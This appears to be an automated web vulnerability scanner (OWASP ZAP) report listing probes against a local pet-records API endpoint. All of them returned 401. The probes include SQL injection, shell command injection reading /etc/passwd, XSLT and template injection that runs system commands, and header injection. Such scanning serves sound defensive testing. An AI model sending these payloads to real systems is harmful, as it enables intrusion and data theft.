* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<xsl:value-of select=\"document('http://host.docker.internal:22')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<xsl:value-of select=\"php:function('exec','erroneous_command 2>&amp;1')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("<xsl:variable name=\"rtobject\" select=\"runtime:getRuntime()\"/>\n<xsl:variable name=\"process\" select=\"runtime:exec($rtobject,'erroneous_command')\"/>\n<xsl:variable name=\"waiting\" select=\"process:waitFor($process)\"/>\n<xsl:value-of select=\"$process\"/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe AND 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe AND 1=2 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe OR 1=1 -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe&cat /etc/passwd&")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe&type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe' AND '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe' AND '1'='2' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe' OR '1'='1' -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe' UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe'&cat /etc/passwd&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe'&type %SYSTEMROOT%\\win.ini&'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe'(")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe') UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe';cat /etc/passwd;'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe';get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe'|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe) UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe;cat /etc/passwd;")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe;get-help #")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe;get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe\" UNION ALL select NULL -- ")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe\"&cat /etc/passwd&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe\"&type %SYSTEMROOT%\\win.ini&\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe\";cat /etc/passwd;\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe\";get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe\"|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("John Doe|type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("Set-cookie: Tamper=29ea0dd3-b565-4e12-8dd3-ffbc4fa933c3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("URL='http://3274445843005029007.owasp.org'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("ZAP %1!s%2!s%3!s%4!s%5!s%6!s%7!s%8!s%9!s%10!s%11!s%12!s%13!s%14!s%15!s%16!s%17!s%18!s%19!s%20!s%21!n%22!n%23!n%24!n%25!n%26!n%27!n%28!n%29!n%30!n%31!n%32!n%33!n%34!n%35!n%36!n%37!n%38!n%39!n%40!n\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("ZAP%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s%n%s\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("\"'")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("\"+response.write(714,580*348,803)+\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("\"/><xsl:value-of select=\"system-property('xsl:vendor')\"/><!--")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("\";print(chr(122).chr(97).chr(112).chr(95).chr(116).chr(111).chr(107).chr(101).chr(110));$var=\"")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("\"><!--#EXEC cmd=\"dir \\\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("\"><!--#EXEC cmd=\"ls /\"--><")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("]]>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("any?\nSet-cookie: Tamper=29ea0dd3-b565-4e12-8dd3-ffbc4fa933c3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("any?\r\nSet-cookie: Tamper=29ea0dd3-b565-4e12-8dd3-ffbc4fa933c3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("any?\r\nSet-cookie: Tamper=29ea0dd3-b565-4e12-8dd3-ffbc4fa933c3\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("any\nSet-cookie: Tamper=29ea0dd3-b565-4e12-8dd3-ffbc4fa933c3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("any\r\nSet-cookie: Tamper=29ea0dd3-b565-4e12-8dd3-ffbc4fa933c3")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("any\r\nSet-cookie: Tamper=29ea0dd3-b565-4e12-8dd3-ffbc4fa933c3\r\n")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("cMAUCmIUPUkVkxPFXiOrjZywJgPaQOWDHUZdypUffonuLRopJksBiMeAWeFrTgHOgeQknKMyvbOPUudXJlIXVcIIwPsJUUtMneLfemrYKfIpIMROkTesBIgFfijuwxfLcwRlbWrTdSGWXgbLrLhvKYyIROLuPHaWKTuCKJHeHrbZRUbxerrJQJaiolLZYNUqixFjmSVthPcrQExrmUmQAQRMYUPuOfWtnLeEiBARbqmpYUCmVPMjiNKDYmEsgTjLLtPVVnymAskqMsHAaIVgCaFoJEdsZucqHNSuThaOuiqChTJUvQtSNbCUgrbORkWsxTiGQbPXHAiaQUngtnZEFtGaBaXZbYKjbjShGtiffDTDGjjbksnAYBTDpohsUVHLlrTbjiiDDqTfVuFkfuROWLehHsMEtQqGrDMvePiLbCMawrSOsOwTNIdfnLmMVyNooQbKxFoWjfmMmmQWkboFDNdjoLPVFJETXmcohkySOqVtNPkqcJHDcFRWiaulMuP)`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("cat /etc/passwd")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("get-help")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("http://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("http://www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("http://www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("http://www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("http://www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("http://www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("https://3274445843005029007%2eowasp%2eorg")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("https://3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("https://3274445843005029007.owasp.org/?John Doe")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("https://\\3274445843005029007.owasp.org")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("response.write(714,580*348,803)")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("system-property('xsl:vendor')/>")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("type %SYSTEMROOT%\\win.ini")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("www.google.com")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("www.google.com/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("www.google.com/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("www.google.com:80/")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("www.google.com:80/search?q=ZAP")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj 1433*5777 zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj#set($x=7498*3015)${x}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj#{1170*4989}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj${8660*9808}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj<%=3871*4193%>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj<p th:text=\"${7548*5019}\"></p>zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj{#1358*5167}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj{1324*9299}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj{@2859*2152}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj{@math key=\"4821\" method=\"multiply\" operand=\"6552\"/}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj{{13430|add:95910}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj{{3212*7597}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj{{=9053*8773}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("zj{{print \"7111\" \"3662\"}}zj")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("{system(\"sleep 15\")}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("{{= global.process.mainModule.require('child_process').execSync('sleep 15').toString() }}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("{{\"\".__class__.__mro__[1].__subclasses__()[157].__repr__.__globals__.get(\"__builtins__\").get(\"__import__\")(\"subprocess\").check_output(\"sleep 15\")}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
* URL: http://host.docker.internal:3299/api/pets/%257BpetId%257D/records/measurements
  * Node Name: `http://host.docker.internal:3299/api/pets/{petId}/records/measurements ()("{{__import__(\"subprocess\").check_output(\"sleep 15\", shell=True)}}")`
  * Method: `POST`
  * Parameter: ``
  * Attack: ``
  * Evidence: `401`
  * Other Info: ``
